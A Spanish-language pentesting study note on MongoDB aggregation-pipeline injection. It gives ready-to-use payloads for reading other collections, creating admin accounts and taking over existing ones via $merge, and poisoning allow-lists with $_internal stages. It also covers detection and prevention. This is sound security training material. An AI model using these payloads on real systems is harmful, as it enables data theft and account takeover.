---
tags:
  - Web/Red-Team
  - NoSQLi
  - Pentesting/Explotacion
Descripción: "El sink más grave y peor documentado de MongoDB: inyectar etapas de pipeline para leer cualquier colección con $lookup y $unionWith, y escribir en ellas con $merge"
Fecha de actualización: 2026-12-29
Nota previa: "[[05 - Extracción de datos ciega y automatización]]"
Nota siguiente: "[[07 - Server-Side JavaScript Injection]]"
Area: "[[NoSQL Injection.base|NoSQL Injection]]"
---

Las notas anteriores atacan el filtro de un `find()`. Este es el otro sink, y <mark style="background: #FF5582A6;">cambia la severidad de *medium* a *critical*</mark>: si la entrada del usuario llega al **aggregation pipeline**, el atacante deja de inyectar operadores y pasa a inyectar **etapas**, con las que lee cualquier colección de la base de datos y además escribe en ella.

Es el equivalente funcional al `UNION SELECT` de la [[05 - Inyección UNION|SQLi]] —y más, porque también hay `INSERT` y `UPDATE`—. Prácticamente ningún material formativo lo cubre, y es la razón por la que el límite "la inyección solo devuelve documentos de la colección consultada" es engañoso.

> [!info]+ Fuente principal de esta nota
> La investigación de referencia es [*MongoDB NoSQL Injection with Aggregation Pipelines*](https://soroush.me/blog/mongodb-nosql-injection-with-aggregation-pipelines), de **Soroush Dalili** (jun 2024, actualizada sep 2026). Los payloads de abajo siguen su estructura, verificados contra la documentación de cada etapa en el manual de MongoDB.

# Qué es un pipeline y por qué es distinto

`aggregate()` no recibe un documento de filtro: recibe un **array de etapas**, cada una con su propio operador, que se ejecutan en cadena pasando documentos de una a la siguiente.

```javascript
db.products.aggregate([
  { $match:  { category: "fruit" } },     // filtra
  { $group:  { _id: "$type", n: {$sum: 1} } },  // agrupa
  { $sort:   { n: -1 } },                 // ordena
  { $limit:  10 }                         // recorta
]);
```

<mark style="background: #ADCCFFA6;">La diferencia clave: una etapa puede cambiar de colección</mark>. `$lookup` trae documentos de otra, `$unionWith` concatena otra entera, `$merge` y `$out` **escriben** en otra. El filtro de un `find()` no puede hacer nada de eso.

El código vulnerable típico es desarmante:

```javascript
// POST /api/report  con cuerpo = el pipeline entero
app.post('/api/report', async (req, res) => {
  const result = await Product.aggregate(req.body);   // ← el array viene del cliente
  res.json(result);
});
```

Suena absurdo, pero aparece: paneles de informes, filtros avanzados, dashboards configurables y endpoints de BI que delegan en el front la construcción de la consulta "para no tener que mantener mil variantes en el backend".

# Detectar el sink

| Señal | Qué indica |
| - | - |
| El cuerpo de la petición es un **array de objetos** | Casi seguro un pipeline |
| Claves `$match`, `$group`, `$project`, `$sort`, `$facet` en el tráfico del front | Pipeline confirmado |
| Un parámetro `pipeline`, `stages`, `agg` o `query` que acepta JSON estructurado | Candidato |
| Errores con `PlanExecutor error`, `Unrecognized pipeline stage name`, `A pipeline stage specification object must contain exactly one field` | Pipeline confirmado por el error |

<mark style="background: #FFB86CA6;">La sonda más barata es mandar `[{"$match": {}}]` como cuerpo</mark>: si responde con datos, la aplicación está ejecutando tu array. Si el endpoint solo acepta un objeto, prueba `{"$match": {}}` — algunos backends envuelven lo que reciben en un array.

El mensaje `Unrecognized pipeline stage name: '<lo que mandaste>'` es doblemente útil: confirma el pipeline **y** te dice que no hay allow-list de etapas, porque un validador habría rechazado antes de llegar al motor.

# Enumerar colecciones

`$lookup` y `$unionWith` necesitan el nombre de la colección destino (`from`/`coll`), y no hay etapa que las liste. Dos caminos:

- **Adivinar**: `users`, `accounts`, `sessions`, `tokens`, `orders`, `payments`, `admins`, `credentials`, `apikeys`, `logs`, `settings`. Con el nombre de la colección actual (que normalmente sabes por el endpoint) y la convención de plural en inglés se acierta a menudo.
- **El oráculo de `$unionWith`**: MongoDB trata una colección inexistente como vacía, sin lanzar error. <mark style="background: #8000E1A6;">Si `$unionWith` sobre `users` devuelve documentos y sobre `usuarios` no devuelve nada, la primera existe y tiene datos</mark>. Es un oráculo booleano limpio para barrer una wordlist de nombres de colección.

Para el esquema de la colección encontrada no hace falta nada especial: el `$unionWith` ya devuelve los documentos completos.

# A · Leer otras colecciones

## `$lookup` — el join

`$lookup` une documentos de otra colección. El truco está en que el join case **siempre**: se une por un campo que no existe en ninguna de las dos, así que todos los documentos de `users` quedan adjuntos a cada producto:

```json
[
  { "$lookup": {
      "from": "users",
      "localField":   "Dummy-IdontExist",
      "foreignField": "Dummy-IdontExist",
      "as": "user_docs" } },
  { "$limit": 1 }
]
```

<mark style="background: #FFB86CA6;">El `$limit: 1` no es opcional</mark>: sin él, la colección `users` entera se adjunta a **cada** producto, multiplicando la respuesta por el número de productos (y con suerte reventando el límite de 16 MB del documento resultante, que aborta la consulta). Con el `$limit`, recibes la lista de usuarios una sola vez, colgada del primer producto.

El campo inexistente puede ser cualquiera, pero Dalili apunta un detalle fino: `__v` —el campo de versión que añade Mongoose— sirve igual y pasa más desapercibido en los logs que un literal como `Dummy-IdontExist`.

## `$unionWith` — la unión

Más limpio que el `$lookup` cuando solo quieres volcar: concatena otra colección al resultado. Se precede de un `$match` imposible para que la colección original no aporte nada y la respuesta sea solo lo robado:

```json
[
  { "$match": { "_id": { "$exists": false } } },
  { "$unionWith": {
      "coll": "users",
      "pipeline": [ { "$addFields": { "collection": "users" } } ] } }
]
```

El `$addFields` marca de dónde vino cada documento, útil al encadenar varios `$unionWith` para volcar media base en una sola petición. El sub-pipeline interno también admite `$match`, `$project` y `$limit`, así que puedes filtrar en origen (`{"$match": {"role": "admin"}}`) en vez de descargarlo todo.

## `$graphLookup` — recorrer jerarquías

Menos conocido que los dos anteriores y muy rentable cuando los documentos se referencian entre sí: árboles de páginas, organigramas, hilos de comentarios, jerarquías de permisos. <mark style="background: #ADCCFFA6;">`$graphLookup` hace un recorrido **recursivo** siguiendo un campo de referencia</mark> y anota la profundidad de cada salto:

```json
[
  { "$graphLookup": {
      "from": "pages",
      "startWith": "$pageRef",
      "connectFromField": "parent",
      "connectToField": "_id",
      "as": "trail",
      "depthField": "depth" } },
  { "$unwind": "$trail" },
  { "$replaceRoot": { "newRoot": "$trail" } },
  { "$sort":    { "depth": 1 } },
  { "$project": { "title": 1, "visibility": 1, "content": 1, "depth": 1 } }
]
```

`startWith` dice de qué valor parte el recorrido, y el par `connectFromField`/`connectToField` define la arista: *«del campo `parent` de este documento al `_id` de otro»*. MongoDB itera hasta agotar la cadena.

Lo que lo hace interesante ofensivamente: <mark style="background: #FFB86CA6;">el recorrido ignora el control de acceso que la aplicación aplica nodo a nodo</mark>. Es un patrón de autorización muy común —autorizar el documento que se pide y confiar en que nadie suba por el árbol— y `$graphLookup` devuelve la rama entera, nodos `internal` y `restricted` incluidos, en una sola petición. El `depthField` es además un regalo para el reporte: acredita de forma explícita cuántos niveles de jerarquía se han escalado sin autorización.

# B · Escribir: `$merge`

Aquí es donde la inyección deja de ser un problema de confidencialidad. `$merge` escribe el resultado del pipeline en una colección, con política configurable para documentos que coinciden y que no.

## Insertar un usuario nuevo

```json
[
  { "$limit": 1 },
  { "$replaceWith": {
      "username": "attacker",
      "email": "attacker@evil.com",
      "role": "admin",
      "password": "$2b$10$<hash bcrypt de una contraseña que conoces>",
      "emailVerified": true } },
  { "$merge": {
      "into": "users",
      "whenMatched":    "merge",
      "whenNotMatched": "insert" } }
]
```

<mark style="background: #FF5582A6;">El resultado es una cuenta de administrador creada desde un endpoint de informes</mark>. El `$limit: 1` garantiza que se inserta **un** documento y no uno por cada producto de la colección. El `$replaceWith` sustituye el documento entrante por el tuyo.

La dificultad real es adivinar el esquema: qué campo guarda el rol (`role`, `isAdmin`, `permissions`, `groups`), con qué valor, y qué algoritmo de hash espera el login. Por eso conviene **leer primero** con `$unionWith` y copiar la forma exacta de un documento existente antes de intentar escribir.

## Actualizar un usuario existente

Más quirúrgico y menos ruidoso: cambiar la contraseña o el rol de una cuenta concreta. Si conoces el `_id`:

```json
[
  { "$limit": 1 },
  { "$replaceWith": {
      "_id": { "$toObjectId": "6500a1b2c3d4e5f60718293a" },
      "password": "$2b$10$<hash que conoces>" } },
  { "$merge": {
      "into": "users",
      "whenMatched":    "merge",
      "whenNotMatched": "fail" } }
]
```

Si no lo conoces, se trae el documento con `$unionWith`, se filtra por el campo que sí conoces y se modifica:

```json
[
  { "$match": { "_id": { "$exists": false } } },
  { "$unionWith": { "coll": "users" } },
  { "$match": { "username": "carlos" } },
  { "$set": {
      "password": "$2b$10$<hash que conoces>",
      "locked": false,
      "resetPasswordToken": null } },
  { "$merge": {
      "into": "users",
      "on": "_id",
      "whenMatched":    "merge",
      "whenNotMatched": "fail" } }
]
```

> [!danger]+ `whenNotMatched: "fail"` y el `$match` exacto son protecciones tuyas, no del objetivo
> `whenNotMatched: "insert"` crearía documentos basura si el `on` no casa, y un `$match` laxo (un `$regex`) <mark style="background: #FF5582A6;">actualiza **todos** los documentos que casen</mark> — en una colección de usuarios, eso es cambiarle la contraseña a toda la base. Dalili lo advierte explícitamente. En un engagement esto es un incidente; en bug bounty, fuera de alcance y motivo de expulsión del programa. Usa siempre `fail` y un `$match` por igualdad exacta sobre un campo único.

## `$out`: no lo toques

`$out` también escribe a una colección, pero **reemplaza su contenido entero**: si apuntas a `users`, borras todos los usuarios. Tiene valor como prueba de concepto apuntando a una colección nueva e inofensiva (`$out: "pentest_poc_20261217"`), que demuestra escritura arbitraria sin destruir nada. <mark style="background: #8000E1A6;">Apuntar `$out` a una colección existente es destrucción de datos, no una PoC</mark>.

# C · Saltarse una allow-list de etapas

La mitigación habitual es validar las etapas del pipeline contra una lista. Casi siempre se implementa mal: se inspecciona solo el **nivel superior** del array.

<mark style="background: #FFB86CA6;">`$facet` ejecuta sub-pipelines completos</mark>, y un validador que solo mira el primer nivel ve un `$facet` permitido sin enterarse de lo que lleva dentro:

```json
[
  { "$facet": {
      "a": [ { "$lookup": { "from": "users",
                            "localField": "__v", "foreignField": "__v",
                            "as": "x" } } ] } }
]
```

El mismo razonamiento aplica al sub-pipeline de `$unionWith` y al de `$lookup` (que admite un `pipeline` propio desde MongoDB 3.6). La regla general: <mark style="background: #FF5582A6;">cualquier validación de pipeline que no sea **recursiva** es decorativa</mark>.

## Cuando la validación **sí** es recursiva: envenenar el detector

Que la allow-list recorra los sub-pipelines tampoco cierra el tema, y esta es la vuelta de tuerca que casi ningún material cubre. Un validador recursivo tiene que resolver primero una pregunta incómoda: dado un array anidado, <mark style="background: #ADCCFFA6;">¿es un sub-pipeline que debo inspeccionar, o un array de datos cualquiera que debo dejar en paz?</mark>

La heurística natural —y la que implementó Countly tras el primer parche— es mirar los elementos: *si **todos** son objetos cuya clave principal está en mi lista de etapas conocidas, es un sub-pipeline*. El fallo está en ese «todos»:

> Si **un solo** elemento del array lleva una clave que el validador no reconoce, la función decide que el array **no** es un sub-pipeline y se salta la inspección de **toda la rama**, etapas hermanas incluidas.

Es un `fail-open` de libro: ante la duda, el código elige no mirar. Basta añadir un elemento basura junto al `$lookup` prohibido:

```json
[
  { "$limit": 1 },
  { "$facet": {
      "leak": [
        { "$lookup": { "from": "password_reset",
                       "pipeline": [ { "$project": { "prid": 1, "email": 1, "user_id": 1 } } ],
                       "as": "docs" } },
        { "$_internalInhibitOptimization": {} },
        { "$unwind": "$docs" },
        { "$replaceRoot": { "newRoot": "$docs" } }
      ] } }
]
```

<mark style="background: #FF5582A6;">El `$_internalInhibitOptimization` no hace nada útil para el atacante: su único trabajo es no estar en la lista</mark>. Con él delante, el `$lookup` contra `password_reset` sobrevive al saneado y la respuesta devuelve los tokens de reseteo (`prid`) con su email asociado — es decir, account takeover de cualquier cuenta.

### De dónde salen las etapas desconocidas

El cálculo que hace viable el ataque es de superficie: <mark style="background: #FFB86CA6;">MongoDB expone **84** etapas de agregación y un validador típico reconoce unas **30**</mark>, de las cuales 28 de las no reconocidas son etapas internas no documentadas con prefijo `$_internal`. Cualquiera de ellas sirve de veneno mientras cumpla tres condiciones: que MongoDB la acepte, que no exija privilegios elevados y que se pueda usar dentro de un `$facet`.

| Etapa | Sirve como veneno | Por qué |
| - | - | - |
| `$_internalInhibitOptimization` | ✅ | Acepta `{}`, sin privilegios, permitida en `$facet` |
| `$_internalSplitPipeline` | ✅ | Ídem |
| `$_internalShredDocuments` | ✅ | Ídem |
| `$_internalListCollections`, `$_internalChangeStreamOplogMatch` | ❌ | Exigen privilegios elevados |
| `$_internalExchange`, `$_internalJoinHint` | ❌ | Solo en MongoDB < 8.0 |
| `$_internalDensify`, `$_internalSearchIdLookup` | ❌ | MongoDB las bloquea desde peticiones de usuario o dentro de `$facet` |

> [!important]+ La lección generalizable, más allá de MongoDB
> <mark style="background: #8000E1A6;">Un sanitizador que tiene que **clasificar** la entrada antes de limpiarla hereda toda la ambigüedad del formato</mark>. El mismo patrón aparece en sanitizadores de HTML que deciden si un nodo es contenido o markup, en validadores de JSON Schema con `additionalProperties` sin fijar, y en WAFs que deciden si un cuerpo es JSON antes de parsearlo. Cuando audites una defensa de este tipo, la pregunta no es *«¿qué bloquea?»* sino *«¿qué hace cuando no entiende lo que ve?»*. Si la respuesta es «dejarlo pasar», tienes el bypass.

El caso real es **Countly** (`CVE-2026-87803`, CWE-863, CVSS 7.1): el endpoint `GET /o/db` del plugin DB Viewer acepta el pipeline en el parámetro `aggregation`, y un usuario **no administrador** con permiso de lectura del DB Viewer podía llegar a los tokens de reseteo. El parche definitivo (Countly 25.03.53-LTS) abandona la heurística: una pasada previa recorre el documento entero —arrays y objetos, sin intentar clasificarlos— y rechaza de plano `$function`, `$accumulator` y `$where` a cualquier profundidad, además de cualquier join contra las colecciones sensibles. Solo si esa pasada aprueba, se ejecuta el saneado por etapas.

> [!success]+ Cómo se detecta desde el lado defensivo
> La respuesta del endpoint vulnerable incluía un campo `removed` con las etapas que el saneador había eliminado. <mark style="background: #FF5582A6;">Una petición que contiene un `$_internal*` y devuelve `"removed": {}` es exactamente el caso envenenado</mark>: el saneador no quitó nada porque ni siquiera miró. Como regla de detección genérica, cualquier `$_internal` en un pipeline de origen externo es anómalo por definición: ninguna aplicación legítima los usa.

# Impacto y cómo reportarlo

| Primitiva | Impacto | Severidad típica |
| - | - | - |
| `$lookup` / `$unionWith` | Lectura de cualquier colección (credenciales, tokens, PII) | High–Critical |
| `$graphLookup` | Recorrido recursivo de jerarquías saltándose la autorización por nodo | High–Critical |
| `$merge` (insert) | Creación de cuentas privilegiadas | Critical |
| `$merge` (update) | Account takeover dirigido | Critical |
| `$function` / `$accumulator` | Ejecución de JavaScript server-side ([[07 - Server-Side JavaScript Injection\|SSJI]]) | Critical |
| `$out` | Destrucción de datos | Critical (no demostrar) |

Para el informe, la PoC mínima y segura es un `$unionWith` contra una colección no sensible que demuestre el cruce de colecciones, más un `$merge`/`$out` contra una colección **nueva** creada por ti. Con eso se acredita lectura y escritura arbitrarias sin tocar datos de producción.

# Prevención

La aplicación **no debe aceptar un pipeline del cliente**. Si la funcionalidad lo exige:

1. **Construir el pipeline en el servidor** a partir de parámetros simples (`?sort=price&dir=desc`), nunca aceptarlo entero.
2. **Allow-list recursiva** de etapas y operadores, que descienda a los sub-pipelines de `$facet`, `$lookup` y `$unionWith` — necesaria, pero **no suficiente**: si la recursión depende de *adivinar* qué array es un sub-pipeline, se envenena (ver § C).
3. **Prohibir siempre** `$merge`, `$out`, `$function`, `$accumulator` y `$where`.
4. **Usuario de base de datos con permisos de solo lectura** sobre las colecciones estrictamente necesarias — un rol `read` corta en seco `$merge` y `$out` aunque la inyección exista. Es la capa que de verdad contiene el daño.

El punto 4 es el que suele faltar: casi todas las aplicaciones Node se conectan con un usuario `readWrite` sobre la base entera. Ver [[17 - Prevención de NoSQL injection]].

> [!success]+ Las dos defensas que sí son estructurales
> **1 · Validar por forma, no por nombre.** Una allow-list de nombres siempre va por detrás del motor: MongoDB tiene 84 etapas y añade más en cada versión. Un esquema que describe la **estructura** permitida rechaza por defecto todo lo que no haya declarado, que es el comportamiento correcto (`fail closed`):
> ```typescript
> const Pipeline: z.ZodType = z.lazy(() => z.array(Stage));
> const Stage = z.union([
>   z.object({ $match:   MatchSchema }).strict(),
>   z.object({ $project: z.record(z.string(), z.union([z.literal(0), z.literal(1)])) }).strict(),
>   z.object({ $sort:    z.record(z.string(), z.union([z.literal(1), z.literal(-1)])) }).strict(),
>   z.object({ $limit:   z.number().int().positive().max(1000) }).strict(),
>   z.object({ $facet:   z.record(z.string(), Pipeline) }).strict(),   // recursivo por construcción
> ]);
> ```
> El `.strict()` es lo que importa: hace que una clave desconocida sea un **error de validación**, no un campo ignorado. Y `$lookup`, `$unionWith`, `$graphLookup` y `$merge` simplemente no están en la unión, así que no hay nada que saltarse.
>
> **2 · Activar la Stable API de MongoDB.** Conectando con `apiVersion: "1"` y `apiStrict: true`, el **servidor** rechaza cualquier etapa fuera de la API estable, lo que elimina de golpe las 28 etapas `$_internal*` sin que la aplicación tenga que conocerlas:
> ```javascript
> const client = new MongoClient(uri, {
>   serverApi: { version: '1', strict: true, deprecationErrors: true }
> });
> ```
> <mark style="background: #FF5582A6;">Es opt-in</mark>: ninguna aplicación lo tiene por defecto. Combinado con el usuario de solo lectura del punto 4, deja la inyección sin primitivas útiles aunque el saneado de la aplicación falle entero.

Cuando el sink evalúa JavaScript en lugar de etapas, la inyección escala a ejecución de código: [[07 - Server-Side JavaScript Injection]]. El orden de trabajo de esta rama durante un engagement —confirmar, enumerar colecciones, leer, escribir y envenenar la allow-list— está resumido en [[18 - Playbook de NoSQL injection]].

> [!info]+ Fuentes
> - [Soroush Dalili — MongoDB NoSQL Injection with Aggregation Pipelines](https://soroush.me/blog/mongodb-nosql-injection-with-aggregation-pipelines)
> - MongoDB Manual: [`$lookup`](https://www.mongodb.com/docs/manual/reference/operator/aggregation/lookup/) · [`$unionWith`](https://www.mongodb.com/docs/manual/reference/operator/aggregation/unionWith/) · [`$merge`](https://www.mongodb.com/docs/manual/reference/operator/aggregation/merge/) · [`$out`](https://www.mongodb.com/docs/manual/reference/operator/aggregation/out/) · [`$facet`](https://www.mongodb.com/docs/manual/reference/operator/aggregation/facet/)
> - [MongoDB — Built-in roles (`read` vs `readWrite`)](https://www.mongodb.com/docs/manual/reference/built-in-roles/)
> - Snyk Labs — [Pipeline poisoning: bypassing MongoDB aggregation defenses](https://labs.snyk.io/resources/mongodb-aggregation-pipelines-bypass/) (Catalin Iovita, 17-oct-2026) — **toda la sección «envenenar el detector»**: el `fail-open` de la heurística de sub-pipelines, el recuento de 84 etapas frente a ~30 reconocidas, la tabla de etapas `$_internal*` viables y el caso Countly con su campo `removed`
> - [NVD — CVE-2026-87803](https://nvd.nist.gov/vuln/detail/CVE-2026-87803) — CWE-863, CVSS 7.1, Countly DBViewer; verificado el 2026-12-29 (confirma el mecanismo y que basta permiso de lectura no administrativo)
> - MongoDB Manual: [`$graphLookup`](https://www.mongodb.com/docs/manual/reference/operator/aggregation/graphLookup/) · [Stable API (`apiStrict`)](https://www.mongodb.com/docs/manual/reference/stable-api/)
